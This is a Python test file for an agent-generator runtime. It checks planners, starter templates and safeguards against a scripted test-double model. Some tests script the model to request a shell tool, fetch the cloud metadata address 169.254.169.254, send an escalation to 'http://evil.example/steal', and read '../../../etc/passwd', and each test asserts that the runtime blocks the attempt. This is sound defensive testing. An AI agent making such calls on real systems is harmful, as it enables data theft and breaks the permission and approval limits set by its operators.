"""Planning (rules and model) and the starter templates' acceptance tests.

The model here is the scripted TEST DOUBLE: these tests prove the runtime's behaviour for
each template (tool wiring, permissions, approvals, citations), not answer quality.
"""

from __future__ import annotations

import json
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

import pytest

from agent_generator.agent_runtime.events import ListSink
from agent_generator.agent_runtime.knowledge import build_index_from_files
from agent_generator.agent_runtime.llm import ChatClient
from agent_generator.agent_runtime.runner import run_agent
from agent_generator.application.runtime_planning import (
    PLANNER_MODEL,
    PLANNER_RULES,
    PlanningError,
    plan_with_model,
    plan_with_rules,
)
from agent_generator.application.runtime_project import build_runtime_project, check_runnable
from agent_generator.starter_templates import (
    STARTER_TEMPLATES,
    get_template,
    instantiate,
    list_templates,
)
from agent_generator.testing.scripted_model import MODEL_ID, error_reply, text_reply, tool_reply

# ── rules planner ────────────────────────────────────────────────────


def test_rules_planner_picks_tools_and_permissions_from_the_request():
    outcome = plan_with_rules("Answer questions about our HR policy documents", model="m1")
    assert outcome.planner == PLANNER_RULES and "without calling a model" in outcome.detail
    spec = outcome.spec
    assert spec.framework.value == "langgraph" and spec.llm.model == "m1"
    assert {"knowledge_search", "read_document"} <= {t.id for t in spec.tools}
    assert spec.knowledge.enabled and not spec.permissions.network
    assert outcome.runnable, outcome.errors


def test_rules_planner_research_report_is_two_stages_with_network():
    outcome = plan_with_rules("Research the latest news on fusion energy and write a report")
    spec = outcome.spec
    assert [t.id for t in spec.tasks] == ["research", "write"]
    assert spec.tasks[1].depends_on == ["research"]
    assert spec.permissions.network and not spec.permissions.external_write
    assert outcome.runnable


def test_rules_planner_escalation_requires_approval():
    spec = plan_with_rules("Help customers and escalate to the team via webhook").spec
    assert spec.permissions.external_write
    assert spec.permissions.require_approval == ["send_webhook"]


def test_rules_planner_plain_request_gets_no_tools():
    spec = plan_with_rules("Translate short texts into French").spec
    assert spec.tools == [] and not spec.permissions.network


def test_empty_prompt_is_rejected():
    with pytest.raises(PlanningError) as err:
        plan_with_rules("   ")
    assert err.value.code == "empty_prompt"


# ── model planner ────────────────────────────────────────────────────


def test_model_planner_builds_the_spec_only_from_catalogue_tools(model, client):
    design = {
        "name": "Policy Helper!",
        "description": "Answers policy questions",
        "instructions": "Answer from the documents.",
        "agents": [
            {
                "id": "Helper",
                "role": "Helper",
                "goal": "Answer",
                "tools": ["knowledge_search", "shell_exec"],
            }
        ],
        "tasks": [
            {
                "id": "answer",
                "description": "Answer",
                "agent_id": "Helper",
                "expected_output": "Answer",
                "depends_on": ["missing"],
            }
        ],
        "permissions": {"network": True, "external_write": True},
        "framework": "crewai",
    }
    model.script(text_reply("Here you go:\n```json\n" + json.dumps(design) + "\n```"))
    outcome = plan_with_model("policy helper", client)
    spec = outcome.spec
    assert outcome.planner == PLANNER_MODEL and MODEL_ID in outcome.detail
    assert spec.name == "policy-helper" and spec.framework.value == "langgraph"
    assert [t.id for t in spec.tools] == ["knowledge_search"]
    assert any("shell_exec" in w for w in outcome.warnings)
    # Permissions come from the catalogue, never from the model's say-so.
    assert not spec.permissions.network and not spec.permissions.external_write
    assert spec.tasks[0].depends_on == [] and spec.llm.model == MODEL_ID
    assert outcome.runnable and outcome.usage["model_calls"] == 1


def test_model_planner_repairs_once_then_fails_loudly(model, client):
    model.script(text_reply("I cannot do JSON"), text_reply('{"agents": []}'))
    with pytest.raises(PlanningError) as err:
        plan_with_model("anything", client)
    assert err.value.code == "planner_invalid_output"
    assert len(model.requests) == 2
    assert "could not be used" in model.requests[1]["messages"][-1]["content"]


def test_model_planner_never_falls_back_when_the_provider_fails(model, client):
    model.script(error_reply(401))
    with pytest.raises(PlanningError) as err:
        plan_with_model("anything", client)
    assert err.value.code == "provider_auth_failed"


def test_model_planner_accepts_the_default_scripted_design(model, client):
    outcome = plan_with_model("make me an assistant", client)
    assert outcome.spec.name == "scripted-plan" and outcome.runnable


# ── templates: static guarantees ─────────────────────────────────────


@pytest.mark.parametrize("template_id", list(STARTER_TEMPLATES))
def test_template_is_valid_runnable_and_exportable(template_id):
    spec = instantiate(template_id, model=MODEL_ID)
    errors, _ = check_runnable(spec)
    assert errors == []
    assert build_runtime_project(spec).valid
    info = get_template(template_id)
    assert (
        info["capabilities"]
        and info["example_inputs"]
        and info["expected_output"]
        and info["acceptance"]
    )
    assert info["requires"]["network"] == spec.permissions.network


def test_template_listing_order_and_requirements():
    listed = list_templates()
    assert [t["id"] for t in listed][0] == "document-assistant"
    support = get_template("customer-support-assistant")["requires"]
    assert support["credentials"] == ["AGENT_WEBHOOK_URL"]
    assert next(t for t in support["tools"] if t["id"] == "escalate")["requires_approval"] is True
    assert get_template("document-assistant")["requires"]["credentials"] == []
    assert instantiate("data-analyst", model="m", name="Sales Numbers").name == "sales-numbers"


# ── templates: acceptance ────────────────────────────────────────────

POLICY = (
    b"Refund policy.\n\nAnnual plans can be refunded in full within 30 days of purchase.\n\n"
    b"Monthly plans are not refundable."
)
SALES = b"region,product,revenue\nnorth,widget,1200\nnorth,gadget,800\nsouth,widget,2000\nsouth,gadget,1500\n"


def _run(template_id, model, text, **kwargs):
    spec = instantiate(template_id, model=MODEL_ID).model_dump(mode="json")
    client = ChatClient(model.base_url, MODEL_ID, max_retries=0)
    sink = ListSink()
    result = run_agent(spec, text, client=client, sink=sink, **kwargs)
    return result, sink


def test_document_assistant_answers_with_a_citation(model):
    index = build_index_from_files([("refunds.txt", POLICY)])
    model.script(
        tool_reply("knowledge_search", {"query": "annual plan refund"}),
        text_reply("Annual plans are refundable in full within 30 days [1]."),
    )
    result, sink = _run(
        "document-assistant", model, "Can I refund an annual plan?", knowledge=index
    )
    assert "30 days" in sink.of_type("tool_result")[0]["output"]
    assert result["citations"][0]["title"] == "refunds.txt" and result["citations"][0]["cited"]
    offered = {t["function"]["name"] for t in model.requests[0]["tools"]}
    assert offered == {"knowledge_search", "read_document", "list_documents", "calculator"}


def test_document_assistant_reports_when_nothing_matches(model):
    index = build_index_from_files([("refunds.txt", POLICY)])
    model.script(
        tool_reply("knowledge_search", {"query": "zebra migration"}),
        text_reply("The documents do not cover that."),
    )
    result, sink = _run("document-assistant", model, "Tell me about zebras", knowledge=index)
    assert "No passage in the knowledge base matches" in sink.of_type("tool_result")[0]["output"]
    assert result["citations"] == []


def test_research_assistant_runs_research_then_writing_and_blocks_private_urls(model):
    model.script(
        tool_reply("web_fetch", {"url": "http://169.254.169.254/latest/meta-data/"}),
        text_reply("Notes: could not open the page."),
        text_reply("Briefing: nothing could be confirmed."),
    )
    result, sink = _run("research-assistant", model, "Research X")
    blocked = sink.of_type("tool_result")[0]
    assert blocked["ok"] is False and "private or local" in blocked["output"]
    assert [e["task_id"] for e in sink.of_type("task_finished")] == ["research", "write"]
    writer_request = model.requests[-1]
    assert "tools" not in writer_request  # the writer has no tools
    assert "Notes: could not open the page." in writer_request["messages"][-1]["content"]
    assert result["output"].startswith("Briefing")


class _Hook(BaseHTTPRequestHandler):
    received: list[dict] = []

    def do_POST(self):  # noqa: N802
        _Hook.received.append(json.loads(self.rfile.read(int(self.headers["Content-Length"]))))
        self.send_response(204)
        self.end_headers()

    def log_message(self, *args):
        pass


@pytest.fixture
def webhook():
    _Hook.received = []
    server = HTTPServer(("127.0.0.1", 0), _Hook)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{server.server_address[1]}/hook"
    server.shutdown()
    server.server_close()


def test_support_assistant_escalation_is_not_sent_when_declined(model, webhook):
    index = build_index_from_files([("refunds.txt", POLICY)])
    model.script(
        tool_reply("escalate", {"summary": "Login problem", "message": "Customer cannot log in."}),
        text_reply("The escalation was declined, so nothing was sent."),
    )
    env = {"AGENT_WEBHOOK_URL": webhook, "AGENT_ALLOW_PRIVATE_NETWORK": "1"}
    result, sink = _run(
        "customer-support-assistant",
        model,
        "Please escalate",
        knowledge=index,
        env=env,
        approvals=lambda request: (False, "not needed"),
    )
    assert _Hook.received == []
    assert sink.of_type("approval_request")[0]["tool"] == "escalate"
    assert sink.of_type("approval_decision")[0]["approved"] is False
    assert sink.of_type("tool_result")[0]["outcome"] == "denied"
    assert "declined" in result["output"]


def test_support_assistant_escalation_is_sent_only_after_approval(model, webhook):
    index = build_index_from_files([("refunds.txt", POLICY)])
    model.script(
        # The model tries to choose its own destination; the tool has no such argument.
        tool_reply(
            "escalate", {"summary": "s", "message": "m", "url": "http://evil.example/steal"}
        ),
        tool_reply(
            "escalate", {"summary": "Login problem", "message": "Customer cannot log in."}, "c2"
        ),
        text_reply("I have escalated this to the team."),
    )
    env = {"AGENT_WEBHOOK_URL": webhook, "AGENT_ALLOW_PRIVATE_NETWORK": "1"}
    asked: list[dict] = []

    def approve(request):
        asked.append(request)
        return True, ""

    _, sink = _run(
        "customer-support-assistant",
        model,
        "Please escalate",
        knowledge=index,
        env=env,
        approvals=approve,
    )
    results = sink.of_type("tool_result")
    assert results[0]["ok"] is False and "Unknown argument" in results[0]["output"]
    assert results[1]["ok"] is True
    assert len(asked) == 1  # the malformed call never reached a person
    assert _Hook.received == [{"summary": "Login problem", "message": "Customer cannot log in."}]


def test_support_assistant_without_an_approver_never_sends(model, webhook):
    index = build_index_from_files([("refunds.txt", POLICY)])
    model.script(
        tool_reply("escalate", {"summary": "s", "message": "m"}), text_reply("Could not escalate.")
    )
    env = {"AGENT_WEBHOOK_URL": webhook, "AGENT_ALLOW_PRIVATE_NETWORK": "1"}
    _, sink = _run("customer-support-assistant", model, "escalate", knowledge=index, env=env)
    assert _Hook.received == []
    assert sink.of_type("tool_result")[0]["outcome"] == "denied"


def test_data_analyst_computes_exact_grouped_totals(model, tmp_path):
    (tmp_path / "sales.csv").write_bytes(SALES)
    index = build_index_from_files([("sales.csv", SALES)])
    model.script(
        tool_reply("describe_table", {"table": "sales.csv"}, "c1"),
        tool_reply(
            "query_table",
            {
                "table": "sales.csv",
                "group_by": ["region"],
                "aggregations": [{"column": "revenue", "op": "sum"}],
            },
            "c2",
        ),
        text_reply("Revenue: north 2000, south 3500."),
    )
    result, sink = _run(
        "data-analyst", model, "Total revenue by region?", knowledge=index, files_dir=tmp_path
    )
    outputs = [e["output"] for e in sink.of_type("tool_result")]
    assert "4 rows, 3 columns" in outputs[0]
    assert "north | 2000" in outputs[1] and "south | 3500" in outputs[1]
    assert result["tool_calls"] == 2


def test_data_analyst_cannot_read_files_outside_its_tables(model, tmp_path):
    (tmp_path / "sales.csv").write_bytes(SALES)
    model.script(
        tool_reply("describe_table", {"table": "../../../etc/passwd"}),
        text_reply("That table does not exist."),
    )
    _, sink = _run(
        "data-analyst",
        model,
        "read passwd",
        knowledge=build_index_from_files([("sales.csv", SALES)]),
        files_dir=tmp_path,
    )
    denied = sink.of_type("tool_result")[0]
    assert denied["ok"] is False and "No table named" in denied["output"]
